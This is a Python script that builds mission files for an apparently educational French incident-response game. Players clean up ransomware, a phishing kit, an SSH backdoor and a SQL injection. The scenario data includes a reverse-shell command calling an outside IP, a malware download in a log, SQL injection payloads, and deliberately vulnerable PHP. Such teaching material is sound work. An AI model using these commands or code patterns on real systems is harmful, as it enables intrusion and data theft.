# -*- coding: utf-8 -*-
# Génère les missions 005 à 010 (JSON) pour Patch Room.
import json, os

import pathlib
OUT = str(pathlib.Path(__file__).resolve().parents[2] / 'Assets/_Project/Data/Resources/Missions')

def proc(pid, user, cpu, cmd, essential=False, respawnCron=None, respawnFile=None):
    p = {"pid": pid, "user": user, "cpu": cpu, "command": cmd, "essential": essential}
    if respawnCron: p["respawnCron"] = respawnCron
    if respawnFile: p["respawnFile"] = respawnFile
    return p

def base_procs():
    return [proc(1, "root", 0.1, "/sbin/init", True), proc(318, "root", 0.2, "sshd", True), proc(422, "root", 0.0, "cron", True)]

def step(title, instruction, done, explanation, hints, implied=False):
    s = {"title": title, "instruction": instruction, "doneWhen": done, "explanation": explanation, "hints": hints}
    if implied: s["impliedByLater"] = True
    return s

cmd = lambda c: {"type": "commandRun", "command": c}
obj = lambda o: {"type": "objective", "objective": o}
grep = lambda f, *w: {"type": "grepFound", "file": f, "mustContain": list(w)}
read = lambda f: {"type": "fileRead", "file": f}
def q(question, choices, answer, explanation): return {"question": question, "choices": choices, "answer": answer, "explanation": explanation}
def warn(when, value, *msg): return {"when": when, "value": value, "message": list(msg)}

missions = []

# ---------------------------------------------------------------- 005 Ransomware
missions.append({
 "id": "005", "title": "Ransomware au cabinet comptable", "reward": 800, "timeLimitMinutes": 0, "signature": "Mme Alaoui",
 "ticket": {"from": "n.alaoui@cabinet-alaoui.ma (expert-comptable)", "priority": "CRITIQUE",
   "subject": "Tous nos fichiers ont un nom bizarre .locked !",
   "body": ["\"Bonjour, ce matin TOUS les dossiers clients du serveur finissent par .locked et on ne peut plus les ouvrir.",
            " Un fichier LISEZ-MOI demande 2 bitcoins. Le serveur rame et les fichiers changent encore pendant qu'on parle !",
            " C'est la période des déclarations fiscales... Faites vite, s'il vous plaît.\""]},
 "role": ["TON RÔLE : tu es connecté (root) au serveur de fichiers 'srv-compta' du cabinet.",
          "TON BUT  : arrêter le chiffrement, supprimer le ransomware et sa relance, et fermer la porte d'entrée du pirate."],
 "machine": {
   "hostname": "srv-compta",
   "users": [{"name": "root", "password": "Cpt#Root-9921!"}, {"name": "alaoui", "password": "Fiscal-Alaoui-77!"}, {"name": "stagiaire", "password": "stagiaire2025"}],
   "files": [
     {"name": "/srv/partage/clients_2025.xlsx.locked", "lines": ["(fichier chiffré : illisible sans la clé du pirate)"]},
     {"name": "/srv/partage/declarations_TVA.pdf.locked", "lines": ["(fichier chiffré : illisible sans la clé du pirate)"]},
     {"name": "/srv/partage/LISEZ-MOI.txt", "lines": ["VOS FICHIERS SONT CHIFFRES !", "Envoyez 2 BTC a l'adresse bc1q-pirate... pour recevoir la cle.",
                                                    "Vous avez 72 heures. Ne contactez pas la police."]},
     {"name": "/usr/local/bin/syncd", "lines": ["ELF (fichier binaire illisible)", "...AES-256 encrypt ... .locked ...", "...LISEZ-MOI.txt ..."]},
     {"name": "/backup/partage-dimanche.tgz", "lines": ["(sauvegarde hors ligne de dimanche : intacte !)"]},
     {"name": "auth.log", "lines": [
        "25/Nov 23:02:10 sshd: Failed password for stagiaire from 194.26.29.120",
        "25/Nov 23:02:14 sshd: Failed password for stagiaire from 194.26.29.120",
        "25/Nov 23:02:19 sshd: Failed password for stagiaire from 194.26.29.120",
        "25/Nov 23:02:25 sshd: Accepted password for stagiaire from 194.26.29.120",
        "25/Nov 23:05:51 sudo: stagiaire : COMMAND=/usr/bin/wget http://194.26.29.120/syncd -O /usr/local/bin/syncd",
        "25/Nov 23:06:30 sudo: stagiaire : COMMAND=crontab (ajout @reboot /usr/local/bin/syncd)",
        "26/Nov 08:31:02 sshd: Accepted password for alaoui from 105.155.12.4 (le bureau, normal)"]}],
   "permissions": [{"file": "/usr/local/bin/syncd", "mode": "755", "owner": "root"}],
   "processes": base_procs() + [proc(610, "root", 1.1, "smbd (partage de fichiers)", True),
                                proc(6666, "root", 88.4, "/usr/local/bin/syncd --encrypt /srv/partage", respawnCron="syncd", respawnFile="/usr/local/bin/syncd")],
   "cron": ["0 1 * * *   /usr/bin/backup.sh /srv/partage", "@reboot     /usr/local/bin/syncd --encrypt /srv/partage", "*/5 * * * * /usr/local/bin/syncd --encrypt /srv/partage"],
   "logins": ["alaoui     105.155.12.4      26/Nov 08:31   (bureau)", "stagiaire  194.26.29.120     25/Nov 23:02   (la nuit !)", "alaoui     105.155.12.4      25/Nov 18:10   (bureau)"]},
 "objectives": [
   {"id": "proc", "label": "chiffrement arrêté", "type": "processKilled", "process": "syncd"},
   {"id": "cron", "label": "relance supprimée", "type": "cronRemoved", "contains": "syncd"},
   {"id": "file", "label": "ransomware supprimé", "type": "fileDeleted", "file": "/usr/local/bin/syncd"},
   {"id": "pwd", "label": "mot de passe 'stagiaire' changé", "type": "passwordChanged", "user": "stagiaire"},
   {"id": "ip", "label": "IP du pirate bloquée", "type": "ipBlocked", "ip": "194.26.29.120"}],
 "warnings": [
   warn("processKilled", "smbd", "ATTENTION : smbd, c'est le PARTAGE DE FICHIERS du cabinet. Sans lui, personne ne travaille."),
   warn("fileDeleted", "/backup/partage-dimanche.tgz", "CATASTROPHE : c'était la sauvegarde qui permettait de tout récupérer SANS payer !",
        "Ne supprime jamais une sauvegarde pendant une attaque."),
   warn("ipBlocked", "105.155.12.4", "Attention : 105.155.12.4 est le BUREAU du cabinet (connexion normale). Débloque-le :  ufw allow 105.155.12.4")],
 "steps": [
   step("Trouver le programme", "Regarde ce qui tourne :  top", cmd("ps"),
        ["[OK] /usr/local/bin/syncd utilise 88 % du processeur avec '--encrypt /srv/partage' : c'est le RANSOMWARE,",
         "     il est en train de chiffrer les fichiers. Chaque seconde compte !"],
        ["Un programme est en train de travailler très fort.", "La commande qui liste les programmes par CPU a 3 lettres.", "Tape exactement :  top"]),
   step("Arrêter le chiffrement", "Arrête-le tout de suite :  kill 6666", obj("proc"),
        ["[OK] Le chiffrement est arrêté. Les fichiers déjà chiffrés restent .locked, mais plus aucun autre ne sera touché."],
        ["Le numéro (PID) de syncd est affiché dans top.", "kill + le PID arrête un programme.", "Tape exactement :  kill 6666"], True),
   step("Chercher les relances", "Regarde les tâches planifiées :  crontab -l", cmd("crontab"),
        ["[OK] DEUX tâches relancent syncd : au démarrage (@reboot) et toutes les 5 minutes (*/5).",
         "     La tâche n°1 (backup.sh) est la sauvegarde normale : on la garde."],
        ["Un ransomware veut revenir après un kill.", "Les tâches automatiques se voient avec crontab.", "Tape exactement :  crontab -l"], True),
   step("Supprimer les relances", "Supprime les tâches pirates :  crontab -d 3  puis  crontab -d 2", obj("cron"),
        ["[OK] Plus aucune relance de syncd. (Supprime bien les DEUX lignes qui contiennent syncd.)"],
        ["Les lignes 2 et 3 lancent syncd.", "Commence par la 3 (sinon les numéros changent).", "Tape :  crontab -d 3  puis  crontab -d 2"]),
   step("Supprimer le ransomware", "Supprime le programme :  rm /usr/local/bin/syncd", obj("file"),
        ["[OK] Le ransomware est supprimé du serveur."],
        ["Le programme est un fichier dans /usr/local/bin.", "rm supprime un fichier.", "Tape exactement :  rm /usr/local/bin/syncd"]),
   step("Comprendre l'entrée", "Regarde comment il est entré :  grep stagiaire auth.log", grep("auth.log", "Accepted", "stagiaire"),
        ["[OK] Le pirate a deviné le mot de passe du compte 'stagiaire' (en 4 essais !), puis a téléchargé syncd.",
         "     Le mot de passe 'stagiaire2025' était beaucoup trop simple."],
        ["Le journal auth.log garde les connexions.", "Cherche le compte qui s'est connecté la nuit.", "Tape exactement :  grep stagiaire auth.log"], True),
   step("Changer le mot de passe", "Change le mot de passe faible :  passwd stagiaire", obj("pwd"),
        ["[OK] Le compte stagiaire a maintenant un mot de passe fort."],
        ["Le pirate connaît le mot de passe de 'stagiaire'.", "La commande passwd change un mot de passe.", "Tape :  passwd stagiaire  (puis 3 mots + chiffre + symbole)"]),
   step("Bloquer le pirate", "Bloque son adresse :  ufw deny 194.26.29.120", obj("ip"),
        ["[OK] Le pirate ne peut plus revenir. Les fichiers .locked seront restaurés depuis la sauvegarde de dimanche."],
        ["L'IP du pirate est dans auth.log.", "C'est celle des connexions de la nuit : 194.26.29.120.", "Tape exactement :  ufw deny 194.26.29.120"])],
 "lesson": ["FICHE DE COURS : RANSOMWARE (RANÇONGICIEL)", "",
   "1. Un ransomware CHIFFRE les fichiers (.locked) et demande une rançon pour la clé.",
   "2. URGENCE : arrêter le programme (kill) pour sauver les fichiers pas encore touchés.",
   "3. Supprimer la PERSISTANCE (cron @reboot, */5) et le fichier du ransomware.",
   "4. NE PAS PAYER : rien ne garantit la clé, et ça finance les pirates.",
   "5. On récupère grâce à une SAUVEGARDE HORS LIGNE (règle 3-2-1). Sans elle, tout est perdu.",
   "6. L'entrée : un mot de passe faible sur SSH. Mots de passe forts + 2FA + bloquer les essais répétés."],
 "quiz": [
   q("Que faire EN PREMIER quand un ransomware chiffre encore des fichiers ?", ["arrêter le programme (kill)", "payer la rançon", "redémarrer le serveur"], 0,
     "Chaque seconde, d'autres fichiers sont chiffrés. Redémarrer le relancerait (@reboot) !"),
   q("Comment récupérer les fichiers .locked sans payer ?", ["avec une sauvegarde hors ligne", "en renommant les fichiers", "avec un antivirus"], 0,
     "Renommer ne déchiffre rien : seule une bonne sauvegarde permet de tout retrouver."),
   q("Par où le pirate est-il entré ?", ["mot de passe faible du compte stagiaire", "une clé USB", "le Wi-Fi des clients"], 0,
     "4 essais ont suffi : 'stagiaire2025' était bien trop simple.")]
})

# ---------------------------------------------------------------- 006 Kit de phishing hébergé
missions.append({
 "id": "006", "title": "Fausse page de banque sur le site de l'école", "reward": 750, "timeLimitMinutes": 0, "signature": "M. Benjelloun",
 "ticket": {"from": "direction@ecole-alamal.ma (directeur)", "priority": "HAUTE",
   "subject": "Notre site héberge une fausse page de banque ?!",
   "body": ["\"Bonjour, la banque nous a appelés : une fausse page de connexion à leur site est hébergée CHEZ NOUS,",
            " sur ecole-alamal.ma, et des gens y tapent leurs codes bancaires !",
            " On n'a rien mis de tel. Notre site risque d'être bloqué. Merci d'enlever ça vite.\""]},
 "role": ["TON RÔLE : tu es connecté (root) au serveur web 'web-ecole' de l'école Al Amal.",
          "TON BUT  : trouver la fausse page, la supprimer avec les mots de passe volés, et fermer l'accès du pirate."],
 "machine": {
   "hostname": "web-ecole",
   "users": [{"name": "root", "password": "Ecole#Root-551!"}, {"name": "webmaster", "password": "ecole123"}],
   "files": [
     {"name": "/var/www/html/index.php", "lines": ["<?php // site de l'école Al Amal : actualités, inscriptions, contact"]},
     {"name": "/var/www/html/.well-known/banque-login/index.php", "lines": ["<!-- copie de la page de connexion d'une vraie banque -->",
        "<form action='save.php'> Identifiant : <input> Mot de passe : <input type=password> </form>"]},
     {"name": "/var/www/html/.well-known/banque-login/victimes.txt", "lines": ["id=AB4521 mdp=Soleil2020", "id=KH9910 mdp=Maroc#55", "id=YT0042 mdp=123456 (et 37 autres lignes...)"]},
     {"name": "ftp.log", "lines": [
        "24/Nov 14:02:11 FTP: login OK webmaster from 105.66.20.4 (le directeur, normal)",
        "25/Nov 03:12:44 FTP: login OK webmaster from 89.248.165.33",
        "25/Nov 03:12:58 FTP: UPLOAD /var/www/html/.well-known/banque-login/index.php from 89.248.165.33",
        "25/Nov 03:13:05 FTP: UPLOAD /var/www/html/.well-known/banque-login/save.php from 89.248.165.33"]},
     {"name": "/var/www/html/.well-known/banque-login/save.php", "lines": ["<?php file_put_contents('victimes.txt', ...); // enregistre les mots de passe tapés"]}],
   "processes": base_procs() + [proc(720, "www-data", 1.3, "apache2 (site web)", True), proc(760, "root", 0.3, "vsftpd (serveur FTP)", True)],
   "ports": [{"port": 21, "service": "vsftpd (FTP)", "address": "0.0.0.0"}, {"port": 22, "service": "ssh", "address": "0.0.0.0"}, {"port": 80, "service": "apache2 (site web)", "address": "0.0.0.0"}]},
 "objectives": [
   {"id": "page", "label": "fausse page supprimée", "type": "fileDeleted", "file": "/var/www/html/.well-known/banque-login/index.php"},
   {"id": "save", "label": "script voleur supprimé", "type": "fileDeleted", "file": "/var/www/html/.well-known/banque-login/save.php"},
   {"id": "pwd", "label": "mot de passe FTP changé", "type": "passwordChanged", "user": "webmaster"},
   {"id": "ip", "label": "IP du pirate bloquée", "type": "ipBlocked", "ip": "89.248.165.33"}],
 "warnings": [
   warn("fileDeleted", "/var/www/html/index.php", "Oups : c'était la VRAIE page d'accueil de l'école ! (Heureusement, on a une copie.)"),
   warn("portBlocked", "80", "ATTENTION : le port 80, c'est le site de l'école ! Rouvre-le :  ufw allow 80"),
   warn("ipBlocked", "105.66.20.4", "Attention : 105.66.20.4 est le directeur (connexion normale). Débloque-le :  ufw allow 105.66.20.4")],
 "steps": [
   step("Trouver la fausse page", "Cherche les fichiers qui parlent de banque :  find banque", cmd("find"),
        ["[OK] Un dossier 'banque-login' est caché dans .well-known (un dossier technique que personne ne regarde)."],
        ["La commande find cherche un mot dans le nom des fichiers.", "Le mot à chercher est 'banque'.", "Tape exactement :  find banque"], True),
   step("Voir les dégâts", "Lis ce qu'elle a volé :  cat /var/www/html/.well-known/banque-login/victimes.txt", read("/var/www/html/.well-known/banque-login/victimes.txt"),
        ["[OK] 40 personnes ont déjà tapé leurs codes bancaires. Il faudra prévenir la banque (elle bloquera ces comptes)."],
        ["Le fichier victimes.txt est dans le dossier trouvé.", "cat affiche un fichier.", "Tape :  cat /var/www/html/.well-known/banque-login/victimes.txt"], True),
   step("Supprimer la page", "Supprime la fausse page :  rm /var/www/html/.well-known/banque-login/index.php", obj("page"),
        ["[OK] La fausse page n'existe plus : les victimes ne peuvent plus être piégées."],
        ["La page s'appelle index.php, dans le dossier banque-login.", "rm + le chemin complet.", "Tape :  rm /var/www/html/.well-known/banque-login/index.php"]),
   step("Supprimer le voleur", "Supprime le script qui enregistre les codes :  rm /var/www/html/.well-known/banque-login/save.php", obj("save"),
        ["[OK] Plus rien n'enregistre de mots de passe."],
        ["save.php écrit les mots de passe dans victimes.txt.", "Il est dans le même dossier.", "Tape :  rm /var/www/html/.well-known/banque-login/save.php"]),
   step("Comprendre l'entrée", "Regarde qui a envoyé ces fichiers :  grep UPLOAD ftp.log", grep("ftp.log", "UPLOAD", "89.248.165.33"),
        ["[OK] Le pirate s'est connecté en FTP avec le compte 'webmaster' à 3h du matin, puis a envoyé la fausse page.",
         "     Il connaissait donc le mot de passe 'ecole123'."],
        ["Les fichiers ont été envoyés par FTP.", "Le journal ftp.log note chaque envoi (UPLOAD).", "Tape exactement :  grep UPLOAD ftp.log"], True),
   step("Changer le mot de passe", "Change le mot de passe FTP :  passwd webmaster", obj("pwd"),
        ["[OK] Le pirate ne peut plus se connecter avec l'ancien mot de passe."],
        ["Le compte utilisé est 'webmaster'.", "passwd change un mot de passe.", "Tape :  passwd webmaster"]),
   step("Bloquer le pirate", "Bloque son adresse :  ufw deny 89.248.165.33", obj("ip"),
        ["[OK] Le pirate est bloqué. Conseil : remplacer FTP par SFTP (chiffré) et activer la 2FA."],
        ["L'IP est dans ftp.log, à 3h du matin.", "C'est 89.248.165.33.", "Tape exactement :  ufw deny 89.248.165.33"])],
 "lesson": ["FICHE DE COURS : KIT DE PHISHING HÉBERGÉ", "",
   "1. Les pirates cachent de fausses pages (banque, poste...) sur des sites honnêtes mal protégés.",
   "2. Les victimes ont confiance car l'adresse du site semble sérieuse.",
   "3. Nettoyer : supprimer la page ET le script qui vole (save.php), prévenir la banque.",
   "4. L'entrée : un mot de passe FTP faible. FTP envoie les mots de passe en clair : préférer SFTP.",
   "5. Surveiller les dossiers cachés (.well-known, .git) : on y trouve souvent des surprises."],
 "quiz": [
   q("Pourquoi les pirates hébergent-ils leur fausse page sur le site de l'école ?", ["parce que le site a l'air honnête", "parce que c'est plus rapide", "pour aider l'école"], 0,
     "Un site légitime inspire confiance et n'est pas encore sur les listes noires."),
   q("Que fait save.php ?", ["il enregistre les mots de passe tapés par les victimes", "il sauvegarde le site", "il rend le site plus rapide"], 0,
     "C'est le 'voleur' : il écrit chaque identifiant dans victimes.txt."),
   q("Quel protocole remplace FTP de façon plus sûre ?", ["SFTP", "HTTP", "Telnet"], 0,
     "SFTP chiffre la connexion : le mot de passe ne circule plus en clair.")]
})

# ---------------------------------------------------------------- 007 Clé SSH + reverse shell
missions.append({
 "id": "007", "title": "Porte dérobée chez TransAtlas", "reward": 850, "timeLimitMinutes": 0, "signature": "Hamza",
 "ticket": {"from": "hamza@transatlas-logistique.ma (responsable IT)", "priority": "HAUTE",
   "subject": "Notre serveur parle tout seul à un inconnu",
   "body": ["\"Salut, notre box internet montre une connexion permanente de notre serveur vers une IP étrangère, port 4444.",
            " On a changé tous les mots de passe la semaine dernière, mais ça continue...",
            " Tu peux regarder ? Le serveur s'appelle srv-transatlas.\""]},
 "role": ["TON RÔLE : tu es connecté (root) au serveur 'srv-transatlas' de la société de transport.",
          "TON BUT  : couper la connexion du pirate, retirer sa clé d'accès cachée et l'empêcher de revenir."],
 "machine": {
   "hostname": "srv-transatlas",
   "users": [{"name": "root", "password": "Trans#Root-3312!"}, {"name": "hamza", "password": "Atlas-Hamza-2025!"}],
   "files": [
     {"name": "/root/.ssh/authorized_keys", "lines": ["ssh-ed25519 AAAAC3Nza...k9 hamza@laptop-hamza (clé légitime de Hamza)"]},
     {"name": "/root/.ssh/authorized_keys2", "lines": ["ssh-rsa AAAAB3NzaC1y...Zq8 root@kali (clé du pirate !)"]},
     {"name": "/var/tmp/.update", "lines": ["#!/bin/bash", "nc -e /bin/sh 37.120.198.77 4444  # ouvre un 'shell inversé' vers le pirate"]},
     {"name": "auth.log", "lines": [
        "18/Nov 10:02:11 sshd: Accepted publickey for root from 41.141.7.9 (Hamza, normal)",
        "19/Nov 02:44:31 sshd: Accepted publickey for root from 37.120.198.77 (clé root@kali)",
        "21/Nov 03:10:02 sshd: Accepted publickey for root from 37.120.198.77 (clé root@kali)",
        "25/Nov 09:15:47 sshd: Accepted publickey for root from 41.141.7.9 (Hamza, normal)"]}],
   "processes": base_procs() + [proc(805, "postgres", 1.8, "postgres (base des livraisons)", True),
                                proc(4444, "root", 0.4, "nc -e /bin/sh 37.120.198.77 4444", respawnCron=".update", respawnFile="/var/tmp/.update")],
   "cron": ["30 2 * * *  /usr/bin/pg_dump livraisons > /backup/livraisons.sql", "*/10 * * * * /var/tmp/.update"],
   "ports": [{"port": 22, "service": "ssh", "address": "0.0.0.0"}, {"port": 5432, "service": "postgres (base)", "address": "127.0.0.1"}],
   "logins": ["root   41.141.7.9        25/Nov 09:15   (Hamza)", "root   37.120.198.77     21/Nov 03:10   (inconnu, la nuit)", "root   37.120.198.77     19/Nov 02:44   (inconnu, la nuit)"]},
 "objectives": [
   {"id": "shell", "label": "shell inversé coupé", "type": "processKilled", "process": "nc -e"},
   {"id": "cron", "label": "relance supprimée", "type": "cronRemoved", "contains": ".update"},
   {"id": "script", "label": "script pirate supprimé", "type": "fileDeleted", "file": "/var/tmp/.update"},
   {"id": "key", "label": "clé SSH du pirate retirée", "type": "fileDeleted", "file": "/root/.ssh/authorized_keys2"},
   {"id": "ip", "label": "IP du pirate bloquée", "type": "ipBlocked", "ip": "37.120.198.77"}],
 "warnings": [
   warn("fileDeleted", "/root/.ssh/authorized_keys", "Attention : c'était la clé LÉGITIME de Hamza. Il ne pourra plus se connecter ! La clé du pirate est dans authorized_keys2."),
   warn("processKilled", "postgres", "ATTENTION : postgres, c'est la base des livraisons ! Les camions ne savent plus où aller..."),
   warn("ipBlocked", "41.141.7.9", "Attention : 41.141.7.9 est Hamza (connexion normale). Débloque-le :  ufw allow 41.141.7.9")],
 "steps": [
   step("Voir les connexions", "Regarde les connexions et les ports :  netstat", cmd("netstat"),
        ["[OK] Rien d'anormal dans les ports qui ÉCOUTENT : la connexion vers le pirate part DE l'intérieur.",
         "     C'est un 'shell inversé' : le serveur appelle le pirate, ce qui traverse la plupart des pare-feux."],
        ["Les connexions réseau se voient avec une commande de 7 lettres.", "Elle commence par net.", "Tape exactement :  netstat"], True),
   step("Trouver le programme", "Liste les programmes :  ps", cmd("ps"),
        ["[OK] 'nc -e /bin/sh 37.120.198.77 4444' : netcat donne un terminal (/bin/sh) au pirate, à distance."],
        ["Regarde la liste des programmes en cours.", "La commande a 2 lettres.", "Tape exactement :  ps"], True),
   step("Couper la connexion", "Arrête le shell inversé :  kill 4444", obj("shell"),
        ["[OK] Connexion coupée. Mais une tâche risque de la relancer..."],
        ["Le PID de nc est dans ps.", "C'est 4444 (comme le port, le pirate aime les nombres faciles).", "Tape exactement :  kill 4444"], True),
   step("Supprimer la relance", "Regarde puis supprime la tâche pirate :  crontab -l  puis  crontab -d 2", obj("cron"),
        ["[OK] La tâche qui relançait /var/tmp/.update toutes les 10 minutes est supprimée."],
        ["Une tâche cron relance le script toutes les 10 minutes.", "C'est la ligne n°2 (la n°1 est la sauvegarde de la base).", "Tape :  crontab -d 2"]),
   step("Supprimer le script", "Supprime le script caché :  rm /var/tmp/.update", obj("script"),
        ["[OK] Le script du pirate est supprimé."],
        ["Le script est un fichier caché dans /var/tmp.", "Son nom commence par un point.", "Tape exactement :  rm /var/tmp/.update"]),
   step("Trouver la clé cachée", "Cherche comment il entre sans mot de passe :  find authorized", cmd("find"),
        ["[OK] Deux fichiers ! authorized_keys (la clé de Hamza) et authorized_keys2 (root@kali, le pirate).",
         "     Avec une CLÉ SSH, changer les mots de passe ne sert à rien : c'est pour ça qu'il revenait."],
        ["Les clés SSH autorisées sont dans un fichier 'authorized_keys'.", "Cherche ce mot avec find.", "Tape exactement :  find authorized"], True),
   step("Retirer la clé du pirate", "Supprime la clé du pirate :  rm /root/.ssh/authorized_keys2", obj("key"),
        ["[OK] La porte dérobée est fermée. La clé de Hamza, elle, est toujours là."],
        ["La clé du pirate est marquée root@kali.", "Elle est dans authorized_keys2 (pas dans authorized_keys !).", "Tape :  rm /root/.ssh/authorized_keys2"]),
   step("Bloquer le pirate", "Bloque son adresse :  ufw deny 37.120.198.77", obj("ip"),
        ["[OK] Le pirate est bloqué. Conseil : interdire la connexion directe de root en SSH."],
        ["L'IP du pirate apparaît dans ps et dans auth.log.", "C'est 37.120.198.77.", "Tape exactement :  ufw deny 37.120.198.77"])],
 "lesson": ["FICHE DE COURS : CLÉ SSH ET SHELL INVERSÉ", "",
   "1. Une CLÉ SSH permet d'entrer sans mot de passe : changer les mots de passe ne suffit pas !",
   "2. Les pirates cachent leur clé dans des fichiers peu surveillés (authorized_keys2).",
   "3. Un SHELL INVERSÉ (nc -e /bin/sh IP port) : le serveur appelle le pirate, de l'intérieur vers l'extérieur.",
   "4. Nettoyer : couper la connexion, supprimer la relance (cron) et le script, retirer la clé.",
   "5. Prévenir : vérifier régulièrement les clés autorisées et interdire 'root' en SSH (PermitRootLogin no)."],
 "quiz": [
   q("Pourquoi le pirate revenait-il malgré les nouveaux mots de passe ?", ["il avait ajouté sa propre clé SSH", "il devinait les mots de passe", "le serveur était trop vieux"], 0,
     "Une clé SSH autorisée suffit pour entrer, sans aucun mot de passe."),
   q("Un 'shell inversé', c'est :", ["le serveur qui ouvre une connexion vers le pirate", "un terminal à l'envers", "un antivirus"], 0,
     "La connexion part de l'intérieur, donc les pare-feux la laissent souvent passer."),
   q("Quelle clé fallait-il garder ?", ["celle de hamza@laptop-hamza", "celle de root@kali", "aucune"], 0,
     "Supprimer la clé légitime aurait bloqué Hamza, le vrai administrateur.")]
})

# ---------------------------------------------------------------- 008 Injection SQL
missions.append({
 "id": "008", "title": "Injection SQL sur la boutique de babouches", "reward": 900, "timeLimitMinutes": 0, "signature": "Karima",
 "ticket": {"from": "karima@babouches-fes.ma (gérante)", "priority": "CRITIQUE",
   "subject": "Nos clients reçoivent des emails d'arnaque avec leurs vraies commandes",
   "body": ["\"Bonjour, plusieurs clients ont reçu des emails d'arnaque qui citent leur nom, leur adresse et leurs commandes",
            " sur notre boutique. Quelqu'un a volé notre base de clients ?",
            " Le site tourne sur le serveur 'shop-fes'. Merci de regarder en urgence.\""]},
 "role": ["TON RÔLE : tu es connecté (root) au serveur 'shop-fes' de la boutique en ligne.",
          "TON BUT  : trouver l'attaque, bloquer le pirate, supprimer la copie des données et protéger les secrets."],
 "machine": {
   "hostname": "shop-fes",
   "users": [{"name": "root", "password": "Fes#Root-7781!"}, {"name": "shopdb", "password": "Babouche2024"}],
   "files": [
     {"name": "/var/www/html/produit.php", "lines": ["<?php $id = $_GET['id'];", "$sql = \"SELECT * FROM produits WHERE id = \" . $id;   // DANGER : pas de requête préparée !"]},
     {"name": "/var/www/html/config.php", "lines": ["<?php // connexion à la base", "$db_user = 'shopdb';", "$db_pass = 'Babouche2024';"]},
     {"name": "/var/www/html/export_clients.sql", "lines": ["-- copie de la table clients (fichier créé par le pirate, téléchargeable par tout le monde !)",
        "INSERT INTO clients VALUES ('Amine B.', 'Rabat', 'amine@...', 'commande 312 : babouches rouges T42');", "... (1 840 clients)"]},
     {"name": "access.log", "lines": [
        "25/Nov 11:20:01 102.50.8.14 \"GET /produit.php?id=12 HTTP/1.1\" 200",
        "25/Nov 22:41:10 45.155.205.86 \"GET /produit.php?id=12' HTTP/1.1\" 500 (erreur SQL)",
        "25/Nov 22:41:35 45.155.205.86 \"GET /produit.php?id=12 UNION SELECT nom,adresse,email FROM clients HTTP/1.1\" 200",
        "25/Nov 22:43:02 45.155.205.86 \"GET /produit.php?id=12 UNION SELECT user,password FROM admin HTTP/1.1\" 200",
        "25/Nov 22:47:19 45.155.205.86 \"GET /export_clients.sql HTTP/1.1\" 200 (1,2 Mo téléchargés)",
        "26/Nov 09:02:44 102.50.8.14 \"GET /panier HTTP/1.1\" 200"]}],
   "permissions": [{"file": "/var/www/html/config.php", "mode": "644", "owner": "www-data"}, {"file": "/var/www/html/export_clients.sql", "mode": "644", "owner": "www-data"}],
   "processes": base_procs() + [proc(730, "www-data", 1.6, "nginx: worker process", True), proc(915, "mysql", 3.2, "mysqld", True)],
   "ports": [{"port": 22, "service": "ssh", "address": "0.0.0.0"}, {"port": 80, "service": "nginx (site web)", "address": "0.0.0.0"}, {"port": 3306, "service": "mysql (base)", "address": "127.0.0.1"}]},
 "objectives": [
   {"id": "ip", "label": "IP du pirate bloquée", "type": "ipBlocked", "ip": "45.155.205.86"},
   {"id": "dump", "label": "copie des clients supprimée", "type": "fileDeleted", "file": "/var/www/html/export_clients.sql"},
   {"id": "config", "label": "config.php protégé (600)", "type": "fileMode", "file": "/var/www/html/config.php", "mode": "600"},
   {"id": "pwd", "label": "mot de passe de la base changé", "type": "passwordChanged", "user": "shopdb"}],
 "warnings": [
   warn("processKilled", "mysqld", "ATTENTION : mysqld, c'est la base de la boutique (produits, commandes). Plus aucune vente !"),
   warn("ipBlocked", "102.50.8.14", "Attention : 102.50.8.14 est un client normal qui regarde les produits. Débloque-le :  ufw allow 102.50.8.14"),
   warn("fileDeleted", "/var/www/html/produit.php", "Oups : c'était la page des produits. Il fallait la CORRIGER (requête préparée), pas la supprimer.")],
 "steps": [
   step("Trouver l'attaque", "Cherche les requêtes bizarres :  grep UNION access.log", grep("access.log", "UNION", "45.155.205.86"),
        ["[OK] 'UNION SELECT ... FROM clients' dans l'adresse : c'est une INJECTION SQL.",
         "     Le pirate ajoute sa propre requête à celle du site et lit toute la base."],
        ["Le journal du site s'appelle access.log.", "Les injections SQL contiennent souvent le mot UNION.", "Tape exactement :  grep UNION access.log"], True),
   step("Bloquer le pirate", "Bloque son adresse :  ufw deny 45.155.205.86", obj("ip"),
        ["[OK] Le pirate est bloqué. Mais il a eu le temps de faire une copie..."],
        ["L'IP est dans les lignes avec UNION.", "C'est 45.155.205.86.", "Tape exactement :  ufw deny 45.155.205.86"]),
   step("Trouver la copie", "Cherche le fichier exporté :  find sql", cmd("find"),
        ["[OK] export_clients.sql est dans /var/www/html : TOUT LE MONDE peut le télécharger depuis Internet !"],
        ["Le pirate a créé un fichier avec les données.", "Il finit par .sql.", "Tape exactement :  find sql"], True),
   step("Supprimer la copie", "Supprime-la :  rm /var/www/html/export_clients.sql", obj("dump"),
        ["[OK] Plus personne ne peut télécharger les données des clients depuis le site."],
        ["Le fichier est export_clients.sql.", "rm + le chemin complet.", "Tape :  rm /var/www/html/export_clients.sql"]),
   step("Voir les droits", "Affiche les droits des fichiers :  ls -l", cmd("ls"),
        ["[OK] config.php est en 644 : lisible par tous. Il contient le mot de passe de la base !"],
        ["Les droits se voient avec ls et une option.", "L'option est -l (comme 'long').", "Tape exactement :  ls -l"], True),
   step("Protéger config.php", "Rends-le lisible seulement par son propriétaire :  chmod 600 /var/www/html/config.php", obj("config"),
        ["[OK] config.php n'est plus lisible par n'importe quel programme du serveur."],
        ["600 = seul le propriétaire peut lire et écrire.", "chmod change les droits.", "Tape :  chmod 600 /var/www/html/config.php"]),
   step("Changer le mot de passe", "Le pirate a pu lire le mot de passe de la base :  passwd shopdb", obj("pwd"),
        ["[OK] Mot de passe changé. Il reste à corriger produit.php avec des requêtes préparées (le développeur s'en charge)."],
        ["Le compte de la base s'appelle shopdb.", "passwd change un mot de passe.", "Tape :  passwd shopdb"])],
 "lesson": ["FICHE DE COURS : INJECTION SQL", "",
   "1. Le site colle ce que tape le visiteur directement dans sa requête SQL (id=12 ...).",
   "2. Le pirate ajoute 'UNION SELECT ... FROM clients' et lit toute la base.",
   "3. Signes : erreurs 500, mots UNION / SELECT / ' dans access.log.",
   "4. Réaction : bloquer l'IP, supprimer les copies de données, changer les mots de passe exposés.",
   "5. LA VRAIE CORRECTION : des REQUÊTES PRÉPARÉES (le visiteur ne peut plus modifier la requête).",
   "6. La loi (protection des données) oblige souvent à prévenir les clients touchés."],
 "quiz": [
   q("Quel mot trahit souvent une injection SQL dans les journaux ?", ["UNION", "HELLO", "PING"], 0,
     "UNION SELECT permet de coller une requête du pirate à celle du site."),
